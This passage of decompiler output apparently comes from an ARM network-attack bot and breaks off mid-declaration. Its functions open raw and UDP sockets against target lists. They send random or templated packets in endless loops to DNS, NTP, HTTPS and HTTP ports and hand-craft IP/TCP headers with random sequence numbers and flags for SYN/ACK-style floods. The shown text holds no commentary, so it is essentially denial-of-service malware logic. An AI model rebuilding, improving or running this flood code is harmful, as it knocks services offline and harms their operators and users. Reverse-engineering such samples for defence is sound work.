  int local_240;
  int local_23c;
  undefined4 local_238;
  undefined4 local_234;
  undefined4 local_230;
  undefined4 local_22c;
  undefined4 local_228;
  undefined4 local_224;
  undefined4 local_220;
  undefined4 local_21c;
  undefined4 local_218;
  undefined4 local_214;
  undefined4 local_210;
  undefined4 local_20c;
  undefined2 local_38;
  ushort uStack_36;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  uVar3 = FUN_0000b7d0(param_3,param_4,7,0x35);
  if (0xfffd0000 < uVar3 * 0x10000 - 0x10000) {
    uVar3 = 0x35;
  }
  local_24c = FUN_00033818();
  iVar4 = FUN_0004aa7c(param_1,4);
  if (((param_2 != 0 && param_1 != 0) && (iVar8 = 0, iVar4 != 0)) &&
     (iVar11 = iVar8, iVar14 = iVar8, param_1 != 0)) {
    do {
      while (iVar9 = *(int *)(param_2 + 0x10), *(undefined4 *)(iVar8 + iVar4) = 0xffffffff,
            0xfffffffd < iVar9 - 1U) {
LAB_0000ca60:
        iVar11 = iVar11 + 1;
        iVar8 = iVar8 + 4;
        param_2 = param_2 + 0x18;
        if (iVar11 == param_1) goto LAB_0000cb10;
      }
      iVar9 = FUN_00049ebc(2,2,0x11);
      if (iVar9 < 0) goto LAB_0000ca60;
      local_34 = *(undefined4 *)(param_2 + 0x10);
      local_2c = 0;
      local_30 = 0;
      _local_38 = CONCAT22((ushort)(uVar3 >> 8) | (ushort)((uVar3 & 0xff) << 8),2);
      iVar5 = FUN_00049970(iVar9,&local_38,0x10);
      if (iVar5 == 0) {
        *(int *)(iVar8 + iVar4) = iVar9;
        iVar14 = iVar14 + 1;
        goto LAB_0000ca60;
      }
      iVar11 = iVar11 + 1;
      FUN_0004ce30(iVar9);
      iVar8 = iVar8 + 4;
      param_2 = param_2 + 0x18;
    } while (iVar11 != param_1);
LAB_0000cb10:
    while (0 < iVar14) {
      iVar8 = 0;
      iVar11 = 0;
      do {
        if (-1 < *(int *)(iVar8 + iVar4)) {
          uVar3 = local_24c & 3;
          local_24c = local_24c + 1;
          if (uVar3 == 1) {
            local_20c = 0;
            local_238 = 0x1b;
            local_234 = 0;
            local_230 = 0;
            local_22c = 0;
            local_228 = 0;
            local_224 = 0;
            local_220 = 0;
            local_21c = 0;
            local_218 = 0;
            local_214 = 0;
            local_210 = 0;
            uVar1 = FUN_00033818();
            local_210 = CONCAT31(local_210._1_3_,uVar1);
            uVar1 = FUN_00033818();
            local_210._0_2_ = CONCAT11(uVar1,(undefined1)local_210);
            uVar1 = FUN_00033818();
            local_210._0_3_ = CONCAT12(uVar1,(undefined2)local_210);
            uVar1 = FUN_00033818();
            local_210 = CONCAT13(uVar1,(undefined3)local_210);
            uVar1 = FUN_00033818();
            local_20c = CONCAT31(local_20c._1_3_,uVar1);
            uVar1 = FUN_00033818();
            local_20c._0_2_ = CONCAT11(uVar1,(undefined1)local_20c);
            uVar1 = FUN_00033818();
            local_20c._0_3_ = CONCAT12(uVar1,(undefined2)local_20c);
            uVar1 = FUN_00033818();
            local_240 = 0x30;
            local_20c = CONCAT13(uVar1,(undefined3)local_20c);
          }
          else if (uVar3 == 2) {
            thunk_FUN_0003cfdc(&local_238,DAT_0000ce24,0x5e);
            local_240 = 0x5e;
          }
          else if (uVar3 == 0) {
            uVar3 = FUN_00033818();
            puVar6 = *(undefined1 **)(DAT_0000ce14 + (uVar3 & 3) * 4);
            uVar3 = FUN_00033818();
            iVar9 = uVar3 + (uint)((ulonglong)uVar3 * (ulonglong)DAT_0000ce18 >> 0x23) * -10;
            uVar1 = FUN_00033818();
            local_238 = CONCAT31(local_238._1_3_,uVar1);
            uVar2 = FUN_00033818();
            uVar1 = (undefined1)local_238;
            local_230 = 0;
            local_234 = 0x100;
            local_238 = (uint)CONCAT12(1,CONCAT11(uVar2,uVar1));
            local_22c = CONCAT31(local_22c._1_3_,(char)(iVar9 + 4));
            if (iVar9 + 4 < 1) {
              local_244 = 0x10;
              iVar12 = 0xd;
              iVar13 = 0xe;
              iVar5 = 0xf;
              iVar10 = 0x13;
              iVar16 = 0x14;
              iVar9 = 0x15;
              iVar15 = 0x16;
              local_240 = 0x11;
              local_23c = 0x12;
            }
            else {
              iVar12 = iVar9 + 0x11;
              iVar5 = 0xd;
              do {
                uVar3 = FUN_00033818();
                iVar10 = iVar5 + 1;
                *(char *)((int)&local_238 + iVar5) =
                     (char)uVar3 +
                     (char)(uint)((ulonglong)uVar3 * (ulonglong)DAT_0000ce1c >> 0x23) * -0x1a + 'a';
                iVar5 = iVar10;
              } while (iVar10 != iVar12);
              local_244 = iVar9 + 0x14;
              local_240 = iVar9 + 0x15;
              local_23c = iVar9 + 0x16;
              iVar15 = iVar9 + 0x1a;
              iVar13 = iVar9 + 0x12;
              iVar5 = iVar9 + 0x13;
              iVar10 = iVar9 + 0x17;
              iVar16 = iVar9 + 0x18;
              iVar9 = iVar9 + 0x19;
            }
            *(undefined1 *)((int)&local_238 + iVar12) = 3;
            *(undefined1 *)((int)&local_238 + iVar13) = *puVar6;
            *(undefined1 *)((int)&local_238 + iVar5) = puVar6[1];
            *(undefined1 *)((int)&local_238 + local_244) = puVar6[2];
            *(undefined1 *)((int)&local_238 + local_240) = 0;
            *(undefined1 *)((int)&local_238 + local_23c) = 0;
            if (0 < iVar15) {
              local_240 = iVar15;
            }
            *(undefined1 *)((int)&local_238 + iVar10) = 1;
            *(undefined1 *)((int)&local_238 + iVar16) = 0;
            *(undefined1 *)((int)&local_238 + iVar9) = 1;
            if (iVar15 < 1) goto LAB_0000ccbc;
          }
          else {
            thunk_FUN_0003cfdc(&local_238,DAT_0000ce20,0xe3);
            local_240 = 0xe3;
          }
          iVar9 = FUN_00049d30(*(undefined4 *)(iVar8 + iVar4),&local_238,local_240,0x4000);
          if (iVar9 < 0) {
            piVar7 = (int *)FUN_00042ab8();
            if ((*piVar7 != 0xb) && (*piVar7 != 4)) {
              FUN_0004ce30(*(undefined4 *)(iVar8 + iVar4));
              iVar14 = iVar14 + -1;
              *(undefined4 *)(iVar8 + iVar4) = 0xffffffff;
            }
          }
        }
LAB_0000ccbc:
        iVar11 = iVar11 + 1;
        iVar8 = iVar8 + 4;
      } while (iVar11 != param_1);
    }
  }
  FUN_0004b1e0(iVar4);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000ce28 @ 0000ce28
// ---------------------------------------------------------

int FUN_0000ce28(undefined4 param_1,uint param_2,undefined4 param_3)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  undefined2 local_40;
  ushort uStack_3e;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  int local_30;
  undefined2 local_2c;
  undefined2 local_2a;
  undefined4 local_28;
  int local_24 [2];
  
  local_24[0] = 0;
  local_28 = 4;
  iVar1 = FUN_00049ebc(2,1,0);
  if (-1 < iVar1) {
    uVar2 = FUN_00041168(iVar1,3,0);
    FUN_00041168(iVar1,4,uVar2 | 0x800);
    local_34 = 0;
    local_38 = 0;
    _local_40 = CONCAT22((ushort)(param_2 >> 8) | (ushort)((param_2 & 0xff) << 8),2);
    local_3c = param_1;
    iVar3 = FUN_00049970(iVar1,&local_40,0x10);
    if ((iVar3 < 0) && (piVar4 = (int *)FUN_00042ab8(), *piVar4 != 0x73)) {
      FUN_0004ce30(iVar1);
      return -1;
    }
    local_2c = 4;
    local_2a = 0;
    local_30 = iVar1;
    iVar3 = FUN_00041968(&local_30,1,param_3);
    if ((iVar3 < 1) || (iVar3 = FUN_00049a28(iVar1,1,4,local_24,&local_28), iVar3 != 0)) {
      FUN_0004ce30(iVar1);
    }
    else {
      if (local_24[0] == 0) {
        return iVar1;
      }
      FUN_0004ce30(iVar1);
    }
  }
  return -1;
}

// ---------------------------------------------------------
// Function: FUN_0000cf64 @ 0000cf64
// ---------------------------------------------------------

void FUN_0000cf64(undefined4 param_1,undefined4 param_2,uint param_3,uint param_4,uint param_5,
                 uint param_6,byte param_7,undefined4 param_8,int param_9,undefined1 param_10)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  ushort uVar4;
  int local_5e4;
  uint local_5e0;
  int local_5dc;
  undefined1 local_5d8;
  undefined1 local_5d7;
  ushort local_5d6;
  ushort local_5d4;
  undefined2 local_5d2;
  undefined1 local_5d0;
  undefined1 local_5cf;
  undefined2 local_5ce;
  undefined4 local_5cc;
  undefined4 local_5c8;
  ushort local_5c4;
  ushort local_5c2;
  uint uStack_5c0;
  uint uStack_5bc;
  byte local_5b8;
  byte local_5b7;
  ushort local_5b6;
  undefined2 local_5b4;
  undefined1 auStack_5b0 [1400];
  undefined2 local_38;
  ushort uStack_36;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  if (param_9 < 0) {
    param_9 = 0;
  }
  else {
    iVar3 = 0x578;
    if (0x578 < param_9) {
      local_5dc = 0x58c;
      uVar4 = 0xa005;
      local_5e0 = 0x8c05;
      local_5e4 = 0x5a0;
      goto LAB_0000cff0;
    }
  }
  iVar3 = param_9;
  uVar2 = iVar3 * 0x10000 + 0x140000;
  local_5e4 = iVar3 + 0x28;
  local_5e0 = uVar2 >> 8 & 0xff00 | uVar2 >> 0x18;
  local_5dc = iVar3 + 0x14;
  uVar4 = (ushort)((uint)(local_5e4 * 0x10000) >> 8) |
          (ushort)(byte)((uint)(local_5e4 * 0x10000) >> 0x18);
LAB_0000cff0:
  FUN_00047be0(&local_5d8,0,local_5e4);
  local_5d8 = 0x45;
  local_5d7 = 0;
  local_5d6 = uVar4;
  iVar1 = FUN_00033818();
  local_5d4 = (ushort)((uint)(iVar1 << 0x10) >> 8) | (ushort)(byte)((uint)iVar1 >> 8);
  local_5cf = 6;
  local_5d0 = param_10;
  local_5d2 = 0;
  local_5cc = FUN_00033818();
  local_5ce = 0;
  local_5c8 = param_2;
  local_5ce = FUN_0001621c(&local_5d8,0x14);
  local_5c4 = (ushort)(param_3 >> 8) | (ushort)((param_3 & 0xff) << 8);
  uVar4 = (ushort)(param_4 >> 8) | (ushort)((param_4 & 0xff) << 8);
  uStack_5bc = param_6 >> 0x18 | (param_6 & 0xff0000) >> 8 | (param_6 & 0xff00) << 8 |
               param_6 << 0x18;
  uStack_5c0 = param_5 >> 0x18 | (param_5 & 0xff0000) >> 8 | (param_5 & 0xff00) << 8 |
               param_5 << 0x18;
  local_5b8 = local_5b8 & 0x5f | 0x50;
  local_5c2 = uVar4;
  uVar2 = FUN_00033818();
  iVar1 = ((uVar2 & 0xffff1fff) + 0x400) * 0x10000;
  local_5b6 = (ushort)((uint)iVar1 >> 8) | (ushort)(byte)((uint)iVar1 >> 0x18);
  local_5b7 = param_7 & 1 | param_7 & 2 | param_7 & 4 | param_7 & 0x10 | local_5b7 & 0xc0;
  if (iVar3 != 0) {
    FUN_00033a48(auStack_5b0,iVar3);
  }
  local_5b4 = 0;
  local_5b4 = FUN_0001626c(&local_5d8,&local_5c4,local_5e0,local_5dc);
  _local_38 = CONCAT22(uVar4,2);
  local_2c = 0;
  local_30 = 0;
  local_34 = param_2;
  FUN_00049dec(param_1,&local_5d8,local_5e4,0x4000,&local_38,0x10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000d238 @ 0000d238
// ---------------------------------------------------------

void FUN_0000d238(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  uint uVar9;
  uint uVar10;
  int extraout_r1;
  undefined4 local_2c [2];
  
  uVar1 = FUN_0000b7d0(param_3,param_4,4,0x40);
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar3 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  if ((param_2 != 0 && param_1 != 0) && (iVar4 = FUN_00049ebc(2,3,6), -1 < iVar4)) {
    local_2c[0] = 1;
    iVar5 = FUN_00049e74(iVar4,param_2 == 0 || param_1 == 0,3,local_2c,4);
    if (-1 < iVar5) {
      do {
        uVar6 = FUN_00033818();
        while( true ) {
          uVar9 = uVar2 & 0xffff;
          if ((uVar2 & 0xffff) == 0xffff) {
            uVar9 = FUN_00033818();
            uVar9 = uVar9 % 0xfffe + 1 & 0xffff;
          }
          uVar10 = uVar3 & 0xffff;
          if ((uVar3 & 0xffff) == 0xffff) {
            uVar10 = FUN_00033818();
            uVar10 = uVar10 % 0xfffe + 1 & 0xffff;
          }
          FUN_0003e380(uVar6,param_1);
          iVar5 = *(int *)(extraout_r1 * 0x18 + param_2 + 0x10);
          if (0xfffffffd < iVar5 - 1U) break;
          uVar6 = FUN_0002d528();
          uVar7 = FUN_0002d528();
          uVar8 = FUN_0002d544(uVar1);
          FUN_0000cf64(iVar4,iVar5,uVar10,uVar9,uVar6,uVar7,0x12,0,0,uVar8);
          uVar6 = FUN_00033818();
        }
      } while( true );
    }
    FUN_0004ce30(iVar4);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000d45c @ 0000d45c
// ---------------------------------------------------------

void FUN_0000d45c(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int local_b8c;
  int local_b88;
  uint local_b84;
  byte local_b7c;
  undefined1 local_b7b;
  undefined1 local_b7a;
  undefined1 local_b79;
  undefined1 local_b78;
  undefined1 local_b77;
  undefined1 local_b76;
  undefined1 local_b75;
  undefined1 local_b74;
  undefined1 local_b73;
  undefined1 local_b72;
  undefined1 local_b71;
  undefined1 local_b70;
  undefined1 local_b6f;
  undefined1 local_b6e;
  undefined1 local_b6d;
  undefined1 local_b6c;
  undefined1 local_b6b;
  undefined1 local_b6a;
  undefined1 local_b69;
  undefined1 local_b68;
  undefined1 local_b67;
  undefined1 local_b66;
  byte local_b65;
  undefined1 local_b64;
  undefined1 auStack_b63 [1439];
  undefined1 local_5c4;
  undefined1 local_5c3;
  undefined1 local_5c2;
  undefined1 local_5c1;
  undefined1 local_5c0;
  undefined1 local_5bf;
  undefined1 auStack_5be [1394];
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c [2];
  
  local_b84 = FUN_0000b7d0(param_3,param_4,7,0x1bb);
  if (local_b84 * 0x10000 - 0x10000 < 0xfffd0001) {
    local_b84 = local_b84 & 0xffff;
  }
  else {
    local_b84 = 0x1bb;
  }
  uVar1 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  local_b8c = FUN_0000b7d0(param_3,param_4,0,0x44c);
  if (param_2 != 0 && param_1 != 0) {
    if (local_b8c < 0x40) {
      local_b8c = 0x40;
    }
    else if (0x558 < local_b8c) {
      local_b8c = 0x558;
    }
    iVar2 = FUN_0004aa7c(param_1,4);
    if (iVar2 != 0) {
      if (param_1 != 0) {
        iVar8 = 0;
        iVar7 = 0;
        local_b88 = 0;
        uVar6 = uVar1 & 0xffff;
LAB_0000d56c:
        do {
          *(undefined4 *)(iVar7 + iVar2) = 0xffffffff;
          if ((*(int *)(param_2 + 0x10) - 1U < 0xfffffffd || *(int *)(param_2 + 0x10) == -2) &&
             (iVar3 = FUN_00049ebc(2,2,0x11), -1 < iVar3)) {
            if ((uVar1 & 0xffff) != 0xffff) {
              local_2c[0] = 1;
              FUN_00049e74(iVar3,1,2,local_2c,4);
              local_48 = 0;
              local_44 = 0;
              local_40 = 0;
              local_4c = CONCAT22((ushort)(uVar6 >> 8) | (ushort)((uVar6 & 0xff) << 8),2);
              FUN_000498e8(iVar3,&local_4c,0x10);
            }
            local_38 = *(undefined4 *)(param_2 + 0x10);
            local_3c = CONCAT22((ushort)(local_b84 >> 8) | (ushort)((local_b84 & 0xff) << 8),2);
            local_30 = 0;
            local_34 = 0;
            iVar4 = FUN_00049970(iVar3,&local_3c,0x10);
            if (iVar4 == 0) {
              iVar8 = iVar8 + 1;
              local_b88 = local_b88 + 1;
              *(int *)(iVar7 + iVar2) = iVar3;
              iVar7 = iVar7 + 4;
              param_2 = param_2 + 0x18;
              uVar6 = uVar6 + 1 & 0xffff;
              if (iVar8 == param_1) break;
              goto LAB_0000d56c;
            }
            FUN_0004ce30(iVar3);
          }
          iVar8 = iVar8 + 1;
          iVar7 = iVar7 + 4;
          param_2 = param_2 + 0x18;
          uVar6 = uVar6 + 1 & 0xffff;
        } while (iVar8 != param_1);
        while (0 < local_b88) {
          iVar7 = 0;
          iVar8 = 0;
          do {
            if (-1 < *(int *)(iVar7 + iVar2)) {
              uVar1 = FUN_00033818();
              iVar3 = local_b8c + -0x20 +
                      uVar1 + (uint)((ulonglong)uVar1 * (ulonglong)DAT_0000d8fc >> 0x23) * -0x21;
              local_5c4 = 0x40;
              local_5c3 = 0;
              local_5c2 = 0;
              local_5c1 = 0;
              local_5c0 = 0;
              local_5bf = 1;
              if (0 < iVar3) {
                FUN_00033a48(auStack_5be,iVar3);
              }
              iVar4 = iVar3 + 6;
              if (0x577 < iVar4) {
                iVar4 = 0x578;
              }
              uVar1 = FUN_00033818();
              local_b7c = ~((byte)~(byte)(((uVar1 & 0xf) << 0x1a) >> 0x18) >> 2);
              local_b78 = 1;
              local_b77 = 8;
              local_b79 = 0;
              local_b7b = 0;
              local_b7a = 0;
              local_b76 = FUN_00033818();
              local_b75 = FUN_00033818();
              local_b74 = FUN_00033818();
              local_b73 = FUN_00033818();
              local_b72 = FUN_00033818();
              local_b71 = FUN_00033818();
              local_b70 = FUN_00033818();
              local_b6f = FUN_00033818();
              local_b6e = 8;
              local_b6d = FUN_00033818();
              local_b6c = FUN_00033818();
              local_b6b = FUN_00033818();
              local_b6a = FUN_00033818();
              local_b69 = FUN_00033818();
              local_b68 = FUN_00033818();
              local_b67 = FUN_00033818();
              local_b66 = FUN_00033818();
              if (iVar4 + 0x1b < 0x5b9) {
                uVar1 = iVar3 + 4U;
                if (0x3ffe < iVar3 + 4U) {
                  uVar1 = 0x3fff;
                }
                local_b65 = (byte)(uVar1 >> 8) & 0x3f | 0x40;
                local_b64 = (undefined1)uVar1;
                if (0 < iVar4) {
                  thunk_FUN_0003cfdc(auStack_b63,&local_5c4,iVar4);
                }
                if ((0 < iVar4 + 0x19) &&
                   (iVar3 = FUN_00049d30(*(undefined4 *)(iVar7 + iVar2),&local_b7c,iVar4 + 0x19,
                                         0x4000), iVar3 < 0)) {
                  piVar5 = (int *)FUN_00042ab8();
                  if ((*piVar5 != 0xb) && (*piVar5 != 4)) {
                    FUN_0004ce30(*(undefined4 *)(iVar7 + iVar2));
                    local_b88 = local_b88 + -1;
                    *(undefined4 *)(iVar7 + iVar2) = 0xffffffff;
                  }
                }
              }
            }
            iVar8 = iVar8 + 1;
            iVar7 = iVar7 + 4;
          } while (param_1 != iVar8);
        }
      }
      FUN_0004b1e0(iVar2);
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000d900 @ 0000d900
// ---------------------------------------------------------

void FUN_0000d900(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int *piVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  undefined4 local_84;
  uint local_80;
  uint local_7c;
  uint local_78;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  undefined4 local_58;
  uint local_40;
  undefined2 local_3c;
  ushort uStack_3a;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  uint local_2c;
  
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0x7b);
  if (uVar2 * 0x10000 - 0x10000 < 0xfffd0001) {
    uVar2 = uVar2 & 0xffff;
  }
  else {
    uVar2 = 0x7b;
  }
  iVar3 = FUN_0004aa7c(param_1,4);
  if (((param_2 != 0 && param_1 != 0) && (iVar7 = 0, iVar3 != 0)) &&
     (iVar9 = iVar7, iVar10 = iVar7, param_1 != 0)) {
    do {
      while (iVar8 = *(int *)(param_2 + 0x10), *(undefined4 *)(iVar7 + iVar3) = 0xffffffff,
            0xfffffffd < iVar8 - 1U) {
LAB_0000d984:
        iVar9 = iVar9 + 1;
        iVar7 = iVar7 + 4;
        param_2 = param_2 + 0x18;
        if (iVar9 == param_1) goto LAB_0000da30;
      }
      iVar8 = FUN_00049ebc(2,2,0x11);
      if (iVar8 < 0) goto LAB_0000d984;
      local_38 = *(undefined4 *)(param_2 + 0x10);
      local_30 = 0;
      local_34 = 0;
      _local_3c = CONCAT22((ushort)(uVar2 >> 8) | (ushort)((uVar2 & 0xff) << 8),2);
      iVar4 = FUN_00049970(iVar8,&local_3c,0x10);
      if (iVar4 == 0) {
        *(int *)(iVar7 + iVar3) = iVar8;
        iVar10 = iVar10 + 1;
        goto LAB_0000d984;
      }
      iVar9 = iVar9 + 1;
      FUN_0004ce30(iVar8);
      iVar7 = iVar7 + 4;
      param_2 = param_2 + 0x18;
    } while (iVar9 != param_1);
LAB_0000da30:
    while (0 < iVar10) {
      iVar7 = 0;
      iVar9 = 0;
      do {
        if (-1 < *(int *)(iVar7 + iVar3)) {
          local_2c = FUN_00033818();
          uVar2 = local_2c & 1;
          if (uVar2 == 0) {
            local_84 = 0x1b;
            local_80 = uVar2;
            local_7c = uVar2;
            local_78 = uVar2;
            local_74 = uVar2;
            local_70 = uVar2;
            local_6c = uVar2;
            local_68 = uVar2;
            local_64 = uVar2;
            local_60 = uVar2;
            local_5c = local_2c;
            local_58 = uVar2;
            uVar1 = FUN_00033818();
            local_58 = CONCAT31(local_58._1_3_,uVar1);
            uVar1 = FUN_00033818();
            local_58._0_2_ = CONCAT11(uVar1,(undefined1)local_58);
            uVar1 = FUN_00033818();
            local_58._0_3_ = CONCAT12(uVar1,(undefined2)local_58);
            uVar1 = FUN_00033818();
            local_58 = CONCAT13(uVar1,(undefined3)local_58);
            uVar5 = 0x30;
          }
          else {
            FUN_00047be0(&local_84,0,0x48);
            local_40 = local_2c;
            uVar5 = 0x48;
            local_84 = 0x2a030017;
          }
          iVar8 = FUN_00049d30(*(undefined4 *)(iVar7 + iVar3),&local_84,uVar5,0x4000);
          if (iVar8 < 0) {
            piVar6 = (int *)FUN_00042ab8();
            if ((*piVar6 != 0xb) && (*piVar6 != 4)) {
              FUN_0004ce30(*(undefined4 *)(iVar7 + iVar3));
              iVar10 = iVar10 + -1;
              *(undefined4 *)(iVar7 + iVar3) = 0xffffffff;
            }
          }
        }
        iVar9 = iVar9 + 1;
        iVar7 = iVar7 + 4;
      } while (iVar9 != param_1);
    }
  }
  FUN_0004b1e0(iVar3);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000db78 @ 0000db78
// ---------------------------------------------------------

void FUN_0000db78(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  undefined4 uVar6;
  uint uVar7;
  undefined4 uVar8;
  uint uVar9;
  uint uVar10;
  int extraout_r1;
  int iVar11;
  undefined4 uVar12;
  int iVar13;
  undefined4 local_2c [2];
  
  uVar1 = FUN_0000b7d0(param_3,param_4,4,0x40);
  uVar2 = FUN_0000b7d0(param_3,param_4,7,0xffff);
  uVar3 = FUN_0000b7d0(param_3,param_4,6,0xffff);
  if ((param_2 != 0 && param_1 != 0) && (iVar4 = FUN_00049ebc(2,3,6), -1 < iVar4)) {
    local_2c[0] = 1;
    iVar5 = FUN_00049e74(iVar4,param_2 == 0 || param_1 == 0,3,local_2c,4);
    if (-1 < iVar5) {
      iVar5 = FUN_0002d528();
      do {
        uVar6 = FUN_00033818();
        while( true ) {
          uVar9 = uVar2 & 0xffff;
          if ((uVar2 & 0xffff) == 0xffff) {
            uVar9 = FUN_00033818();
            uVar9 = uVar9 % 0xfffe + 1 & 0xffff;
          }
          uVar10 = uVar3 & 0xffff;
          if ((uVar3 & 0xffff) == 0xffff) {
            uVar10 = FUN_00033818();
            uVar10 = uVar10 % 0xfffe + 1 & 0xffff;
          }
          FUN_0003e380(uVar6,param_1);
          iVar11 = extraout_r1 * 0x18 + param_2;
          if (0xfffffffd < *(int *)(iVar11 + 0x10) - 1U) break;
          uVar7 = FUN_00033818();
          if ((uVar7 & 1) == 0) {
            iVar13 = FUN_0002d528();
          }
          else {
            uVar7 = FUN_00033818();
            iVar13 = (uVar7 & 0xffff) + iVar5;
          }
          uVar7 = FUN_00033818();
          if ((uVar7 & 1) == 0) {
            uVar6 = 0x14;
          }
          else {
            uVar6 = 4;
          }
          uVar12 = *(undefined4 *)(iVar11 + 0x10);
          uVar8 = FUN_0002d544(uVar1);
          FUN_0000cf64(iVar4,uVar12,uVar10,uVar9,iVar13,0,uVar6,0,0,uVar8);
          uVar6 = FUN_00033818();
        }
      } while( true );
    }
    FUN_0004ce30(iVar4);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000ddd0 @ 0000ddd0
// ---------------------------------------------------------

void FUN_0000ddd0(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int extraout_r1;
  int iVar7;
  uint uVar8;
  undefined1 auStack_78 [64];
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined1 local_2c;
  undefined1 local_2b;
  
  iVar1 = FUN_0000b7d0(param_3,param_4,7,0x50);
  if (0xfffd0000 < iVar1 * 0x10000 - 0x10000U) {
    iVar1 = 0x50;
  }
  if (param_2 == 0 || param_1 == 0) {
    return;
  }
  do {
    do {
      do {
        uVar2 = FUN_00033818();
        FUN_0003e380(uVar2,param_1);
        iVar3 = *(int *)(extraout_r1 * 0x18 + param_2 + 0x10);
      } while (0xfffffffd < iVar3 - 1U);
      iVar4 = FUN_0000ce28(iVar3,iVar1,600);
      iVar3 = DAT_0000e0c4;
    } while (iVar4 < 0);
    iVar7 = 0;
    do {
      iVar5 = FUN_00049d30(iVar4,iVar3 + iVar7,0x18 - iVar7,0x4000);
      iVar7 = iVar7 + iVar5;
      if (iVar5 < 1) goto LAB_0000de34;
    } while (iVar7 < 0x18);
    if (iVar7 == 0x18) {
      iVar7 = 0;
      iVar3 = FUN_000241c4(auStack_78,0x40,0,4,0,0,0,0);
      if (0 < iVar3) {
        do {
          iVar5 = FUN_00049d30(iVar4,auStack_78 + iVar7,iVar3 - iVar7,0x4000);
          iVar7 = iVar7 + iVar5;
          if (iVar5 < 1) break;
        } while (iVar7 < iVar3);
      }
      local_2b = 0xff;
      local_30 = 0xff7f0300;
      local_2c = 0xff;
      iVar3 = FUN_000241c4(auStack_78,0x40,0,4,0,0,&local_30,6);
      if (0 < iVar3) {
        iVar7 = 0;
        do {
          iVar5 = FUN_00049d30(iVar4,auStack_78 + iVar7,iVar3 - iVar7,0x4000);
          iVar7 = iVar7 + iVar5;
          if (iVar5 < 1) break;
        } while (iVar7 < iVar3);
      }
      uVar8 = 0;
      iVar3 = 0;
      while( true ) {
        iVar7 = 0;
        local_30 = 0xffffff7f;
        iVar3 = FUN_000241c4(auStack_78,0x40,0,8,0,iVar3,&local_30,4);
        if (iVar3 < 1) break;
        do {
          iVar5 = FUN_00049d30(iVar4,auStack_78 + iVar7,iVar3 - iVar7,0x4000);
          iVar7 = iVar7 + iVar5;
          if (iVar5 < 1) goto LAB_0000de34;
        } while (iVar7 < iVar3);
        if (iVar7 != iVar3) break;
        if ((uVar8 & 0xf) == 0) {
          local_34 = local_30;
          local_38 = local_30;
          iVar7 = FUN_000241c4(auStack_78,0x40,0,6,0,0,&local_38,8);
          iVar3 = 0;
          if (0 < iVar7) {
            do {
              iVar5 = FUN_00049d30(iVar4,auStack_78 + iVar3,iVar7 - iVar3,0x4000);
              iVar3 = iVar3 + iVar5;
              if (iVar5 < 1) goto LAB_0000de34;
            } while (iVar3 < iVar7);
            if (iVar3 != iVar7) break;
          }
        }
        uVar8 = uVar8 + 1;
        if (uVar8 == 0) {
          iVar3 = 0;
        }
        else {
          uVar6 = FUN_00033818();
          iVar3 = (uVar6 % 0x7fff) * 2 + 1;
        }
      }
    }
LAB_0000de34:
    FUN_0004ce30(iVar4);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_0000e0c8 @ 0000e0c8
// ---------------------------------------------------------

void FUN_0000e0c8(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  uint uVar4;
  int iVar5;
  int *piVar6;
  int extraout_r1;
  int iVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  char *local_4f4;
  char *local_4f0;
  char *local_4ec;
  int local_4e8;
  uint local_4e4;
  int local_4e0;
  int local_4dc;
  undefined1 auStack_4d5 [512];
  undefined1 auStack_2d5 [256];
  byte local_1d5 [256];
  char acStack_d5 [64];
  char acStack_95 [32];
  char acStack_75 [32];
  undefined1 local_55;
  undefined1 local_54;
  undefined1 local_53;
  undefined1 local_52;
  undefined1 local_51;
  undefined1 local_50;
  undefined1 local_4f;
  undefined1 local_4e;
  undefined1 local_4d;
  undefined1 local_4c;
  undefined1 local_4b;
  undefined1 local_4a;
  undefined1 local_49;
  undefined1 local_48;
  undefined1 local_47;
  undefined1 local_46;
  undefined1 local_45;
  undefined1 local_44;
  undefined1 local_43;
  undefined1 local_42;
  undefined1 local_41;
  undefined1 local_40;
  undefined1 local_3f;
  undefined1 local_3e;
  undefined1 local_3d;
  byte local_3c;
  byte local_3b;
  byte local_3a;
  byte local_39;
  byte local_38;
  byte local_37;
  byte local_36;
  byte local_35;
  byte local_34;
  byte local_33;
  byte local_32;
